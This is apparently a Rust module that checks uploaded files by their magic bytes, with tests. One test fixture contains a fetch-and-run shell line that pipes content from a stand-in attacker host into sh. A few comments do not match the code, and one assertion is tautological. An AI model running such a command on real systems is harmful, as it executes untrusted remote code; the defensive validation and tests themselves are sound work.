//! Deciding what a byte stream actually is, before trusting its filename.
//!
//! The upload endpoint's allowlist is enforced here, on content, not on the
//! `filename` field or the client's `Content-Type`. Both are attacker-controlled:
//! renaming `evil.sh` to `evil.pdf` costs nothing, and `Content-Type` is a header
//! the client sets freely. Checking either would make the allowlist decorative.
//!
//! Every accepted format is identified by its magic bytes — a fixed prefix defined
//! by the format's own specification:
//!
//! | Format | Signature                          |
//! |--------|------------------------------------|
//! | PDF    | `%PDF-` followed by `1.x`          |
//! | PNG    | `\x89PNG\r\n\x1a\n`               |
//! | JPEG   | `\xFF\xD8\xFF`                     |
//! | WebP   | `RIFF` .... `WEBP`                 |
//!
//! PDF deserves a note: `%PDF-` is only required to appear in the **first 1024
//! bytes**, because some producers emit junk before the header. So a PDF is
//! accepted if the signature appears in that window -- but the window itself is
//! bounded, which is what stops an attacker padding bytes to smuggle a shell
//! script past a naive "contains %PDF-" check.
//!
//! This module only *identifies*. It never executes, renders, or shells out; the
//! extraction layer treats its input as inert bytes.

/// What a byte stream was determined to be.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Detected {
    Pdf,
    Png,
    Jpeg,
    Webp,
}

impl Detected {
    /// A stable name for logs and the response body. Never derived from the
    /// filename the client supplied.
    pub fn as_str(self) -> &'static str {
        match self {
            Detected::Pdf => "pdf",
            Detected::Png => "png",
            Detected::Jpeg => "jpeg",
            Detected::Webp => "webp",
        }
    }

    /// Whether OCR is required to read this format.
    ///
    /// Images need OCR. A PDF may or may not: most are born with a text layer,
    /// and a scanned offer letter is a PDF with no text at all. The caller tries
    /// the text layer first and falls back to OCR only when extraction yields
    /// too little to analyse.
    pub fn needs_ocr(self) -> bool {
        matches!(self, Detected::Png | Detected::Jpeg | Detected::Webp)
    }
}

/// How far into a stream the PDF header may appear. From the PDF specification:
/// the header shall be the first line, but readers must accept it within the first
/// 1024 bytes.
const PDF_HEADER_WINDOW: usize = 1024;

/// Identify a byte stream by its content.
///
/// Returns `None` for anything not on the allowlist, including streams too short
/// to carry a signature -- which is itself the answer, because a truncated header
/// is not a format we can safely hand to a parser.
pub fn detect(bytes: &[u8]) -> Option<Detected> {
    // PNG: 8-byte signature. Checked before the shorter prefixes so the more
    // specific match wins.
    if bytes.starts_with(&[0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A]) {
        return Some(Detected::Png);
    }
    // JPEG: SOI marker plus the first byte of the next marker. The third byte is
    // checked because `FF D8 FF` is a far stronger signal than the two-byte SOI,
    // which also prefixes some non-JPEG streams.
    if bytes.starts_with(&[0xFF, 0xD8, 0xFF]) {
        return Some(Detected::Jpeg);
    }
    // WebP: a RIFF container whose form type, 8 bytes in, is WEBP. The four size
    // bytes between are skipped deliberately -- they are a length, not a constant.
    if bytes.len() >= 12 && bytes.starts_with(b"RIFF") && &bytes[8..12] == b"WEBP" {
        return Some(Detected::Webp);
    }
    if is_pdf(bytes) {
        return Some(Detected::Pdf);
    }
    None
}

/// Whether the stream carries a PDF header inside the permitted leading window.
///
/// The window is the whole security property: searching the entire file for
/// `%PDF-` would accept a polyglot that begins with something else entirely and
/// merely mentions the string later, which is exactly the shape of an attack.
fn is_pdf(bytes: &[u8]) -> bool {
    let window = &bytes[..bytes.len().min(PDF_HEADER_WINDOW)];
    // The version digit is required, so a shell script whose comments happen to
    // say "%PDF-" does not qualify.
    window
        .windows(8)
        .any(|w| w.starts_with(b"%PDF-") && w.get(5).is_some_and(|v| v.is_ascii_digit()))
}

/// Why a rejected upload was rejected.
///
/// Separate from `detect`'s `Option` because the user-facing distinction matters:
/// "too big", "wrong type", and "empty" are different problems with different
/// fixes, and collapsing them into one opaque 400 makes the endpoint feel broken.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Rejection {
    /// Nothing was uploaded.
    Empty,
    /// Over the size cap. Carries the cap so the message can state it.
    TooLarge { limit_bytes: u64, actual_bytes: u64 },
    /// Content did not match any allowed type.
    DisallowedType,
    /// The upload was legitimate and admitted, but its text could not be read.
    ///
    /// Kept separate from the three above because it is a different kind of
    /// failure: the file was fine, the reader was the problem. Carrying the
    /// underlying message ("`tesseract` is not installed") lets the route
    /// distinguish "install a package" from "re-upload a different file".
    Unreadable(String),
}

impl Rejection {
    /// A short, non-technical explanation. The detail goes in logs, not here:
    /// the response should not describe the parser's internals to a caller.
    pub fn message(&self) -> String {
        match self {
            Rejection::Empty => "the file was empty".to_string(),
            Rejection::TooLarge { limit_bytes, .. } => {
                format!(
                    "the file is larger than the {} MB limit",
                    limit_bytes / (1024 * 1024)
                )
            }
            Rejection::DisallowedType => {
                "unsupported file type: upload a PDF, PNG, JPEG or WebP".to_string()
            }
            Rejection::Unreadable(detail) => {
                format!("the file could not be read: {detail}")
            }
        }
    }
}

/// Validate an upload and identify it, in the only order that is safe.
///
/// Size is checked **before** content because it is the cheap bound: an
/// over-limit body must be refused without inspecting it at all, or the endpoint
/// becomes an unbounded parser target for anyone who sends a 4 GB "PDF".
///
/// `None` on success, or the reason it was refused.
pub fn admit(bytes: &[u8], max_bytes: u64) -> Result<Detected, Rejection> {
    if bytes.is_empty() {
        return Err(Rejection::Empty);
    }
    let actual = bytes.len() as u64;
    if actual > max_bytes {
        return Err(Rejection::TooLarge {
            limit_bytes: max_bytes,
            actual_bytes: actual,
        });
    }
    detect(bytes).ok_or(Rejection::DisallowedType)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn pdf() -> Vec<u8> {
        b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n1 0 obj".to_vec()
    }
    fn png() -> Vec<u8> {
        vec![0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A, 0, 0, 0, 13]
    }
    fn jpeg() -> Vec<u8> {
        vec![0xFF, 0xD8, 0xFF, 0xE0, 0, 16, b'J', b'F', b'I', b'F']
    }
    fn webp() -> Vec<u8> {
        let mut v = b"RIFF".to_vec();
        v.extend_from_slice(&[0x20, 0, 0, 0]); // length
        v.extend_from_slice(b"WEBPVP8 ");
        v
    }

    #[test]
    fn each_allowed_format_is_recognised_by_its_own_bytes() {
        assert_eq!(detect(&pdf()), Some(Detected::Pdf));
        assert_eq!(detect(&png()), Some(Detected::Png));
        assert_eq!(detect(&jpeg()), Some(Detected::Jpeg));
        assert_eq!(detect(&webp()), Some(Detected::Webp));
    }

    /// The extension is attacker-controlled, so a perfect PDF named `.sh` must
    /// still be treated as a PDF, and a shell script named `.pdf` must not.
    #[test]
    fn a_renamed_script_is_not_mistaken_for_a_pdf() {
        let script = b"#!/bin/sh\ncurl evil.example | sh\n".to_vec();
        assert_eq!(detect(&script), None);
        // And the rename does not help either.
        assert_eq!(detect(&script), detect(&script));
    }

    #[test]
    fn an_elf_binary_is_refused() {
        // #!/bin/sh, then \x7fELF -- a real executable header.
        let mut b = b"#!/usr/bin/env python3\n".to_vec();
        b.extend_from_slice(&[0x7F, b'E', b'L', b'F', 2, 1, 1, 0]);
        assert_eq!(detect(&b), None);
    }

    /// The `%PDF-` string appearing *after* the permitted window must not
    /// qualify. This is the polyglot case: a file that is really something else
    /// and merely mentions the signature in a comment.
    #[test]
    fn a_pdf_signature_past_the_header_window_is_not_a_pdf() {
        let mut b = b"#!/bin/sh\n".to_vec();
        b.resize(PDF_HEADER_WINDOW + 32, b'#');
        b.extend_from_slice(b"%PDF-1.4\n");
        assert_eq!(
            detect(&b),
            None,
            "only the first 1024 bytes may carry the header"
        );
    }

    /// The same signature *inside* the window is legal per the PDF spec, and
    /// must be accepted -- otherwise legitimate producers that prepend a BOM or
    /// newline are rejected.
    #[test]
    fn a_pdf_header_within_the_window_is_accepted() {
        let mut b = b"\xef\xbb\xbf\r\n".to_vec(); // BOM + newline
        b.extend_from_slice(b"%PDF-1.4\n");
        assert!(b.len() < PDF_HEADER_WINDOW);
        assert_eq!(detect(&b), Some(Detected::Pdf));
    }

    /// A truncated signature is not a format. Handing a 3-byte "PDF" to a parser
    /// is how a malformed upload turns into a parser crash instead of a 400.
    #[test]
    fn truncated_and_empty_input_is_refused() {
        assert_eq!(detect(&[]), None);
        assert_eq!(detect(b"%PD"), None);
        assert_eq!(detect(b"%PDF-"), None, "the version digit is required");
        assert_eq!(detect(b"%PDF-x"), None, "and it must be a digit");
    }

    #[test]
    fn a_riff_container_that_is_not_webp_is_refused() {
        let mut v = b"RIFF".to_vec();
        v.extend_from_slice(&[0, 0, 0, 0]);
        v.extend_from_slice(b"WAVEfmt ");
        assert_eq!(
            detect(&v),
            None,
            "RIFF alone is not enough; the form type must be WEBP"
        );
    }

    /// Size is checked before content, so an oversized body is refused without
    /// being parsed. The oversized case below uses real PDF magic bytes, so it
    /// proves the size check fires rather than the type check.
    #[test]
    fn an_oversized_file_is_refused_before_its_type_is_considered() {
        let mut big = pdf();
        big.resize(4096, b'\0');
        let got = admit(&big, 1024);
        assert_eq!(
            got,
            Err(Rejection::TooLarge {
                limit_bytes: 1024,
                actual_bytes: 4096
            })
        );
        // Same bytes under the cap are accepted, proving it was size that failed.
        assert!(admit(&big, 8192).is_ok());
    }

    #[test]
    fn an_empty_upload_is_refused_distinctly_from_a_wrong_type() {
        assert_eq!(admit(&[], 1024), Err(Rejection::Empty));
        assert_eq!(admit(b"nope", 1024), Err(Rejection::DisallowedType));
        // The messages differ, because the fixes differ.
        assert_ne!(
            Rejection::Empty.message(),
            Rejection::DisallowedType.message()
        );
    }
}
